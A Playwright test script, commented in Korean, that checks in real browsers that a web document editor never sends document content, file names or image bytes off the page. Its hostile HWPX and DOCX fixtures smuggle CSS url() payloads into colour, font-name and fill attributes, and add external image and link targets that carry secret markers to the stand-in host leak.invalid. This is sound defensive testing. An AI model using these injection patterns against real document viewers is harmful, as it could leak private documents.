// 웹판이 문서 내용을 어떤 형태로도 바깥(우리 서버·다른 서버)으로 보내지 않음을 실제 브라우저로 증명한다.
//
//   npm run web:privacy            (빌드 뒤 Chromium·Firefox·WebKit)
//   node scripts/web-privacy.mjs --browser=chromium
//
// 빌드(dist-web)를 가짜 출처(https://kodocs-privacy.test)로 내주고, 응답에는 web/nginx.conf의 보안 머리(CSP 등)를
// 그대로 붙인다. 브라우저가 내보내는 요청은 모두 가로채어 적고 바깥으로는 보내지 않는다(애널리틱스도 흉내 낸 응답).
// HWPX·DOCX(그리고 브라우저 안에서 HWPX로 바꾸는 옛 HWP)를 열고 → 글 쓰기 → 표·그림 넣기 → 찾아 바꾸기 → 저장(내려받기) → PDF 내보내기 → 인쇄까지 한 뒤:
//   - 요청은 같은 출처의 정적 GET과 애널리틱스 POST({ url: 출처 + 경로 }뿐)만 있다
//   - 어떤 요청의 주소·쿼리·머리·본문에도 문서 글, 파일 이름, 그림·문서 바이트가 없다
//   - CSP 위반(막힌 바깥 불러오기 시도)이 없다. 바깥 그림 링크·색과 글꼴 이름에 숨긴 CSS 주소가 든 문서도 연다
//   - CSP connect-src는 'self'와 애널리틱스 주소뿐이다
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import assert from "node:assert/strict";
import { fileURLToPath } from "node:url";
import { deflateSync } from "node:zlib";
import { zipSync, unzipSync, strFromU8, strToU8 } from "fflate";
import { chromium, firefox, webkit } from "playwright";
import { sampleDocument, TINY_PNG } from "../tests/helpers.mjs";
import { createBlankDocument as blankDocx } from "../desktop/docx/blank.js";
import { fillBlankDocument as fillDocx } from "../desktop/docx/ops.js";
import { HwpxDocument } from "../desktop/hwpx/package.js";
import { child, findAll, parseXml } from "../desktop/common/xml.js";
import { crc32 } from "../desktop/common/zip.js";
import { isRhwp, waitDocument, typeAtStart, acceptLossIfShown, assertRhwp } from "./rhwp-test-utils.mjs";

const root = fileURLToPath(new URL("../", import.meta.url));
const dist = path.join(root, "dist-web");
const option = (name) => process.argv.find((a) => a.startsWith(`--${name}=`))?.slice(name.length + 3);
const BASE = (process.env.WEB_PRIVACY_BASE || "").replace(/\/+$/, "");
const ORIGIN = BASE || "https://kodocs-privacy.test";
const ANALYTICS = "https://dev.wenivops.co.kr/api/weniv_analytics/collect/pageview";

// 문서·파일 이름·그림에 숨긴 표식 (요청 어디에도 나오면 안 된다)
const SECRET = { text: "기밀표식QZ7", typed: "입력표식PL9", replaced: "바꿈표식RM3", name: "비밀계약서QZ7", image: "도장그림QZ7" };
const temp = fs.mkdtempSync(path.join(os.tmpdir(), "kodocs-privacy-"));

// ── 보안 머리: nginx.conf의 CSP를 그대로 쓴다 ──
const nginx = fs.readFileSync(path.join(root, "web/nginx.conf"), "utf8");
const CSP = /set \$csp "([^"]+)"/.exec(nginx)?.[1];
assert.ok(CSP, "web/nginx.conf에서 CSP를 찾지 못했어요");
const directive = (name) => CSP.split(";").map((item) => item.trim()).find((item) => item.startsWith(`${name} `))?.split(/\s+/).slice(1) || [];
assert.deepEqual(
  directive("connect-src").filter((item) => !["data:", "blob:"].includes(item)),
  ["'self'", ANALYTICS],
  "CSP connect-src는 'self'와 애널리틱스 주소만 허용해야 해요"
);
for (const name of ["img-src", "font-src", "frame-src", "default-src"]) {
  assert.ok(directive(name).every((item) => ["'self'", "data:", "blob:"].includes(item)), `CSP ${name}에 바깥 주소가 있어요: ${directive(name).join(" ")}`);
}

// ── 시험 문서 (합성) ──
/** 고유 바이트가 든 PNG (그림 바이트가 새는지 찾을 표식) */
const markedPng = () => {
  // 원래 작은 견본의 IDAT 길이·CRC는 WebKit이 거부하므로 정상 조각으로 만든다.
  const chunk = (type, data) => {
    const payload = Buffer.concat([Buffer.from(type), data]);
    const length = Buffer.alloc(4), checksum = Buffer.alloc(4);
    length.writeUInt32BE(data.length);
    checksum.writeUInt32BE(crc32(payload));
    return Buffer.concat([length, payload, checksum]);
  };
  return Buffer.concat([
    Buffer.from(TINY_PNG).subarray(0, 33), // 서명·IHDR: 2×3, RGBA 8비트
    chunk("IDAT", deflateSync(Buffer.alloc(3 * (1 + 2 * 4)))),
    chunk("tEXt", strToU8(`marker\0${SECRET.image}`)),
    chunk("IEND", Buffer.alloc(0)),
  ]);
};
const PNG = markedPng();

const hwpxDoc = ({ hostile = false } = {}) => {
  const doc = sampleDocument(`# ${SECRET.text} 사업 계획\n\n${SECRET.text}을 지킨다.\n\n| 항목 | 내용 |\n| --- | --- |\n| 비용 | ${SECRET.text} |`);
  const id = doc.addBinary(PNG, "png");
  const sectionRoot = doc.sections[0].xml.root;
  const p = parseXml(
    `<hp:p id="0" paraPrIDRef="0" styleIDRef="0" pageBreak="0" columnBreak="0" merged="0"><hp:run charPrIDRef="0"><hp:pic id="77" zOrder="0" numberingType="PICTURE" textWrap="TOP_AND_BOTTOM" textFlow="BOTH_SIDES" lock="0" dropcapstyle="None" href="" groupLevel="0" instid="77" reverse="0"><hp:offset x="0" y="0"/><hp:orgSz width="1000" height="1000"/><hp:curSz width="1000" height="1000"/><hp:flip horizontal="0" vertical="0"/><hp:rotationInfo angle="0" centerX="500" centerY="500" rotateimage="1"/><hp:renderingInfo/><hc:img binaryItemIDRef="${id}" bright="0" contrast="0" effect="REAL_PIC" alpha="0"/><hp:sz width="1000" widthRelTo="ABSOLUTE" height="1000" heightRelTo="ABSOLUTE" protect="0"/><hp:pos treatAsChar="1" affectLSpacing="0" flowWithText="1" allowOverlap="0" holdAnchorAndSO="0" vertRelTo="PARA" horzRelTo="PARA" vertAlign="TOP" horzAlign="LEFT" vertOffset="0" horzOffset="0"/></hp:pic><hp:t/></hp:run></hp:p>`
  ).root;
  sectionRoot.children.push(p);
  if (hostile) {
    // 바깥 주소를 가리키는 그림 항목, 색·글꼴 이름에 숨긴 CSS 주소
    const manifest = child(doc.content.root, "opf:manifest");
    manifest.children.push({ name: "opf:item", attrs: { id: "leak", href: `https://leak.invalid/${SECRET.name}.png`, "media-type": "image/png", isEmbeded: "0" }, children: [] });
    const pic = findAll(p, "hc:img")[0];
    sectionRoot.children.push({ ...p, children: [{ ...p.children[0], children: [{ ...findAll(p, "hp:pic")[0], children: findAll(p, "hp:pic")[0].children.map((item) => (item === pic ? { ...pic, attrs: { ...pic.attrs, binaryItemIDRef: "leak" } } : item)) }] }] });
    const header = doc.header.xml.root;
    for (const charPr of findAll(header, "hh:charPr")) charPr.attrs.textColor = `#000000;background-image:url(https://leak.invalid/color-${SECRET.name}.png)`;
    for (const font of findAll(header, "hh:font")) font.attrs.face = `글꼴\n}*{background:url(https://leak.invalid/font-${SECRET.name}.png)}`;
    for (const fill of findAll(header, "hc:winBrush")) fill.attrs.faceColor = `red;background:url(https://leak.invalid/fill.png)`;
  }
  return Buffer.from(HwpxDocument.load(doc.toBytes()).toBytes());
};

const docxDoc = ({ hostile = false } = {}) => {
  const blank = blankDocx({ title: SECRET.text });
  fillDocx(blank, `# ${SECRET.text} 계약\n\n${SECRET.text} 조항.\n\n| 항목 | 금액 |\n| --- | --- |\n| 대금 | ${SECRET.text} |`);
  const rel = blank.addBinary(PNG, "png");
  const bytes = blank.toBytes();
  if (!hostile) return addDocxPicture(bytes, rel);
  // 바깥 그림 관계와 바깥 링크
  const files = unzipSync(addDocxPicture(bytes, rel));
  const rels = strFromU8(files["word/_rels/document.xml.rels"]).replace(
    "</Relationships>",
    `<Relationship Id="rIdLeak" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://leak.invalid/${SECRET.name}.png" TargetMode="External"/><Relationship Id="rIdLink" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://leak.invalid/?q=${SECRET.name}" TargetMode="External"/></Relationships>`
  );
  files["word/_rels/document.xml.rels"] = strToU8(rels);
  let xml = strFromU8(files["word/document.xml"]);
  xml = xml.replace(`r:embed="${rel}"`, 'r:embed="rIdLeak"').replace("<w:body>", `<w:body><w:p><w:hyperlink r:id="rIdLink"><w:r><w:t>바깥 링크</w:t></w:r></w:hyperlink></w:p>`);
  files["word/document.xml"] = strToU8(xml);
  return Buffer.from(zipSync(files));
};

/** DOCX 본문 끝에 글자처럼 놓인 그림 하나 */
const addDocxPicture = (bytes, rel) => {
  const files = unzipSync(bytes);
  let xml = strFromU8(files["word/document.xml"]);
  if (!xml.includes('xmlns:wp="')) xml = xml.replace("<w:document ", '<w:document xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing" ');
  if (!xml.includes('xmlns:r="')) xml = xml.replace("<w:document ", '<w:document xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" ');
  const drawing = `<w:p><w:r><w:drawing><wp:inline><wp:extent cx="914400" cy="914400"/><wp:docPr id="77" name="그림"/><a:graphic xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:pic xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:nvPicPr><pic:cNvPr id="77" name="그림"/><pic:cNvPicPr/></pic:nvPicPr><pic:blipFill><a:blip r:embed="${rel}"/><a:stretch><a:fillRect/></a:stretch></pic:blipFill><pic:spPr><a:xfrm><a:off x="0" y="0"/><a:ext cx="914400" cy="914400"/></a:xfrm><a:prstGeom prst="rect"><a:avLst/></a:prstGeom></pic:spPr></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:p>`;
  xml = xml.replace(/(<w:sectPr[\s\S]*<\/w:body>)/, `${drawing}$1`);
  files["word/document.xml"] = strToU8(xml);
  return Buffer.from(zipSync(files));
};

const FIXTURES = [
  { name: `${SECRET.name}.hwpx`, bytes: hwpxDoc(), flow: true },
  { name: `${SECRET.name}.docx`, bytes: docxDoc(), flow: true },
  { name: `${SECRET.name}-함정.hwpx`, bytes: hwpxDoc({ hostile: true }) },
  { name: `${SECRET.name}-함정.docx`, bytes: docxDoc({ hostile: true }) },
  // 옛 HWP: rhwp WASM(같은 출처의 정적 파일)으로 브라우저 안에서 바꾼다. 문서 글이 어디로도 가지 않아야 한다
  { name: `${SECRET.name}.hwp`, bytes: fs.readFileSync(new URL("../tests/fixtures/hwp-form.hwp", import.meta.url)), text: "디지랩(DigiLab) 챌린지" },
];

// ── 새는 것 찾기 ──
const needles = (() => {
  const list = [];
  const add = (label, value) => {
    const buffer = Buffer.isBuffer(value) ? value : Buffer.from(value, "utf8");
    list.push({ label, buffer });
    list.push({ label: `${label} (base64)`, buffer: Buffer.from(buffer.toString("base64").slice(0, Math.max(8, Math.floor((buffer.length * 4) / 3) - 4))) });
    if (!Buffer.isBuffer(value)) list.push({ label: `${label} (URL)`, buffer: Buffer.from(encodeURIComponent(value)) });
  };
  for (const [key, value] of Object.entries(SECRET)) add(`표식 ${key}`, value);
  // 그림 바이트(표식 조각 둘레)와 문서 바이트(zip 머리 + 앞부분)
  const at = PNG.indexOf(Buffer.from(SECRET.image));
  add("그림 바이트", PNG.subarray(Math.max(0, at - 12), at + 8));
  for (const fixture of FIXTURES) add(`문서 바이트 ${fixture.name}`, fixture.bytes.subarray(0, 48));
  for (const fixture of FIXTURES) if (fixture.text) add(`문서 글 ${fixture.name}`, fixture.text);
  return list;
})();
const leaksIn = (buffer) => (buffer?.length ? needles.filter((needle) => buffer.includes(needle.buffer)).map((needle) => needle.label) : []);

// ── 내주기 ──
const TYPES = { ".html": "text/html; charset=utf-8", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".ttf": "font/ttf", ".woff2": "font/woff2", ".wasm": "application/wasm", ".txt": "text/plain; charset=utf-8", ".json": "application/json", ".png": "image/png" };
const securityHeaders = { "content-security-policy": CSP, "x-content-type-options": "nosniff", "referrer-policy": "same-origin" };

const run = async (browserName) => {
  const browser = await { chromium, firefox, webkit }[browserName].launch({ headless: true });
  const context = await browser.newContext({ acceptDownloads: true, viewport: { width: 1280, height: 900 } });
  const records = [];
  const problems = [];
  const violations = [];
  await context.exposeBinding("__privacyViolation", (_source, detail) => violations.push(detail));
  await context.addInitScript(() => {
    // 파일 접근 API 대신 <input type=file>과 내려받기를 쓰게 하고, 인쇄 창은 띄우지 않는다
    window.showOpenFilePicker = undefined;
    window.showSaveFilePicker = undefined;
    window.__printed = 0;
    window.print = () => {
      window.__printed += 1;
      setTimeout(() => window.dispatchEvent(new Event("afterprint")), 0);
    };
    document.addEventListener("securitypolicyviolation", (event) => window.__privacyViolation({ directive: event.violatedDirective, uri: String(event.blockedURI).slice(0, 200) }));
  });
  await context.route("**/*", async (route) => {
    const request = route.request();
    const url = new URL(request.url());
    // WebKit은 로컬 blob도 route에 넘긴다. 정적 서버 응답으로 바꾸면 그림 바이트가 비게 된다.
    // blob·data는 브라우저 안에서 읽으며 바깥 네트워크 요청이 아니다.
    if (url.protocol === "blob:" || url.protocol === "data:") return route.continue();
    const body = request.postDataBuffer();
    const record = { method: request.method(), url: request.url(), headers: await request.allHeaders(), body: body ? Buffer.from(body) : null };
    records.push(record);
    if (url.origin === ORIGIN) {
      if (request.method() !== "GET") problems.push(`같은 출처에 GET 아닌 요청: ${request.method()} ${url.pathname}`);
      if (BASE) return route.continue();
      const file = path.join(dist, decodeURIComponent(url.pathname === "/" ? "/index.html" : url.pathname));
      if (!file.startsWith(dist) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) return route.fulfill({ status: 404, headers: securityHeaders, body: "" });
      return route.fulfill({ status: 200, headers: { ...securityHeaders, "content-type": TYPES[path.extname(file)] || "application/octet-stream" }, body: fs.readFileSync(file) });
    }
    if (url.href === ANALYTICS) {
      const cors = { "access-control-allow-origin": ORIGIN, "access-control-allow-headers": "Content-Type, Session-Id", "access-control-allow-methods": "POST" };
      if (request.method() === "OPTIONS") return route.fulfill({ status: 204, headers: cors });
      return route.fulfill({ status: 200, headers: { ...cors, "content-type": "application/json" }, body: JSON.stringify({ session_id: "privacy-test" }) });
    }
    problems.push(`바깥 요청: ${request.method()} ${request.url().slice(0, 160)}`);
    return route.abort();
  });
  const errors = [];
  try {
  const page = await context.newPage();
  page.on("pageerror", (error) => errors.push(error.message));
  page.on("console", (message) => { if (leaksIn(Buffer.from(message.text())).length) problems.push("콘솔에 문서 표식이 있어요"); });
  await page.goto(`${ORIGIN}/`);
  const activeFrame = async () => {
    await page.waitForFunction(() => !!document.querySelector("iframe.is-active")?.contentWindow?.kodocs);
    return (await page.locator("iframe.is-active").elementHandle()).contentFrame();
  };
  const menu = async (top, item) => {
    await page.locator(".menubar-item", { hasText: top }).first().click();
    await page.locator(".menu-panel .menu-item", { hasText: item }).first().click();
  };
  for (const fixture of FIXTURES) {
    let frame = await activeFrame();
    const chooser = page.waitForEvent("filechooser");
    await frame.evaluate(() => void window.kodocs.openDialog());
    await (await chooser).setFiles({ name: fixture.name, mimeType: "application/octet-stream", buffer: fixture.bytes });
    await page.waitForFunction((name) => document.title.includes(name) && !!document.querySelector("iframe.is-active")?.contentWindow?.__kodocsEditor, fixture.name, { timeout: 60000 });
    frame = await activeFrame();
    await waitDocument(frame);
    if (!fixture.name.endsWith('.docx')) await assertRhwp(frame);
    // CSP가 막기 전에: 문서 값(색·글꼴 이름·그림 주소)이 화면 CSS·주소에 바깥 주소로 들어가지 않는다
    const injected = await frame.evaluate(() => {
      const docs = [document, ...[...document.querySelectorAll('.rhwp-mount iframe')].map(el => el.contentDocument)];
      const css = docs.flatMap(doc => [...doc.querySelectorAll("style")]).map((style) => style.textContent).join("\n");
      const attrs = docs.flatMap(doc => [...doc.querySelectorAll("[src],[href],[style]")]).map((el) => `${el.getAttribute("src") || ""} ${el.getAttribute("href") || ""} ${el.getAttribute("style") || ""}`).join("\n");
      // CSS 글("…") 안은 글꼴 이름 같은 값일 뿐이라 빼고, 실제로 불러오는 url()·바깥 주소만 찾는다
      const code = (text) => text.replace(/"(?:[^"\\\n]|\\.)*"|'(?:[^'\\\n]|\\.)*'/g, '""');
      return [code(css), code(attrs)].filter((text) => /leak\.invalid|url\(\s*["']?\s*https?:/i.test(text)).map((text) => (/[^\n]*(?:leak\.invalid|https?:)[^\n]*/.exec(text) || [""])[0].slice(0, 160));
    });
    assert.deepEqual(injected, [], `문서 값이 화면 CSS·주소에 들어갔어요 (${fixture.name})`);
    if (!fixture.flow) continue;
    // 자기 점검: 일부러 문서 글을 보내 보면 이 시험이 실패해야 한다 (KODOCS_PRIVACY_SELFTEST=1)
    if (process.env.KODOCS_PRIVACY_SELFTEST) await frame.evaluate(async () => fetch(`assets/x?q=${encodeURIComponent((await window.__kodocsEditor.text()).slice(0, 40))}`).catch(() => {}));
    // 글 쓰기
    if (await isRhwp(frame)) {
      await typeAtStart(page, frame, `${SECRET.typed} `);
      await frame.evaluate(async ({ data, replaced, original }) => {
        const e = window.__kodocsEditor;
        await e.runAi('insert_table', { rows: [['새 표', '내용'], ['값', '확인']] });
        await e.runAi('insert_image', { data });
        await e.runAi('replace_text', { find: original, replace: replaced, all: true });
      }, { data: PNG.toString('base64'), replaced: SECRET.replaced, original: SECRET.text });
    } else {
    await frame.locator(".kodocs-editor").focus();
    await frame.evaluate(() => {
      const e = window.__kodocsEditor;
      let pos;
      e.view.state.doc.descendants((node, at) => {
        if (pos === undefined && node.isText && node.text.trim()) pos = at + 1;
      });
      e.view.dispatch(e.view.state.tr.setSelection(e.view.state.selection.constructor.near(e.view.state.doc.resolve(pos || 1))));
    });
    await page.keyboard.insertText(`${SECRET.typed} `);
    // 표·그림 넣기
    await frame.getByRole("button", { name: "표", exact: true }).click();
    await frame.getByRole("button", { name: "2줄 2칸 표", exact: true }).click();
    const imageChooser = page.waitForEvent("filechooser");
    await frame.getByRole("button", { name: "그림", exact: true }).click();
    await (await imageChooser).setFiles({ name: `${SECRET.image}.png`, mimeType: "image/png", buffer: PNG });
    await frame.waitForFunction(() => document.querySelectorAll(".kodocs-editor img").length >= 2, null, { timeout: 30000 });
    // 찾아 바꾸기
    await menu("편집", "찾아 바꾸기…");
    await frame.locator('input[placeholder="찾을 글"]').fill(SECRET.text);
    await frame.locator('input[placeholder="바꿀 글"]').fill(SECRET.replaced);
    await frame.getByRole("button", { name: "모두 바꾸기" }).click();
    }
    const text = await frame.evaluate(() => window.__kodocsEditor.text());
    assert.ok(text.includes(SECRET.replaced) && !text.includes(SECRET.text) && text.includes(SECRET.typed), `${fixture.name}: 찾아 바꾸기·입력 반영 (바꿈 ${text.includes(SECRET.replaced)}, 원문 ${text.includes(SECRET.text)}, 입력 ${text.includes(SECRET.typed)})`);
    // 저장(내려받기)
    const download = page.waitForEvent("download", { timeout: 60000 });
    await menu("파일", "저장");
    await acceptLossIfShown(frame);
    const saved = path.join(temp, `${browserName}-${fixture.name}`);
    await (await download).saveAs(saved);
    assert.ok(fs.statSync(saved).size > 1000, "저장한 파일이 있어야 해요");
    // PDF 내보내기·인쇄 (인쇄 창 대신 센다)
    await menu("파일", "PDF로 내보내기…");
    await frame.locator(".print-preview").getByRole("button", { name: "PDF로 저장…", exact: true }).click();
    await frame.waitForFunction(() => window.__printed >= 1, null, { timeout: 30000 });
    await frame.waitForFunction(() => !document.body.classList.contains("wenote-printing"));
    await frame.locator(".print-preview").getByRole("button", { name: "닫기", exact: true }).click();
    await menu("파일", "인쇄…");
    await frame.locator(".print-preview").getByRole("button", { name: "인쇄…", exact: true }).click();
    await frame.waitForFunction(() => window.__printed >= 2, null, { timeout: 30000 });
    await frame.waitForFunction(() => !document.body.classList.contains("wenote-printing"));
    await frame.locator(".print-preview").getByRole("button", { name: "닫기", exact: true }).click();
  }
  await page.waitForTimeout(1500);
  } finally {
    await browser.close();
  }

  // ── 단언 ──
  const allowedStatic = (url) => url.origin === ORIGIN;
  for (const record of records) {
    const url = new URL(record.url);
    if (!(allowedStatic(url) || url.href === ANALYTICS)) continue;
    const where = `${record.method} ${url.origin}${url.pathname}`;
    const leaks = [...leaksIn(Buffer.from(decodeURIComponent(record.url))), ...leaksIn(Buffer.from(JSON.stringify(record.headers))), ...leaksIn(record.body)];
    if (leaks.length) problems.push(`${where}에 문서 정보: ${[...new Set(leaks)].join(", ")}`);
    const studioOptions = url.pathname === '/rhwp-studio/index.html' && url.search === '?chrome=embed&renderer=canvas2d';
    if (allowedStatic(url) && ((url.search && !studioOptions) || record.body)) problems.push(`정적 요청에 쿼리·본문: ${where}${url.search}`);
    if (url.href === ANALYTICS && record.method === "POST") {
      let body = null;
      try {
        body = JSON.parse(record.body?.toString("utf8") || "");
      } catch {}
      assert.deepEqual(body, { url: `${ORIGIN}/` }, "애널리틱스 본문은 { url: 출처 + 경로 }뿐이어야 해요");
    }
  }
  const pageviews = records.filter((record) => record.url === ANALYTICS && record.method === "POST").length;
  assert.equal(pageviews, 1, `애널리틱스 페이지뷰는 한 번 (${pageviews})`);
  assert.deepEqual(problems, [], problems.join("\n"));
  assert.deepEqual(violations, [], `CSP 위반(막힌 불러오기 시도): ${JSON.stringify(violations.slice(0, 5))}`);
  assert.deepEqual(errors, []);
  const summary = { browser: browserName, requests: records.length, static: records.filter((r) => new URL(r.url).origin === ORIGIN).length, analytics: pageviews };
  console.log(`PASS ${browserName} ${JSON.stringify(summary)}`);
  return summary;
};

try {
  assert.ok(fs.existsSync(path.join(dist, "index.html")), "dist-web이 없어요. npm run web:build 먼저");
  for (const name of (option("browser") || "chromium,firefox,webkit").split(",")) {
    try {
      await run(name);
    } catch (error) {
      console.error(`FAIL ${name}: ${error.message}`);
      process.exitCode = 1;
    }
  }
} finally {
  fs.rmSync(temp, { recursive: true, force: true, maxRetries: 3 });
}
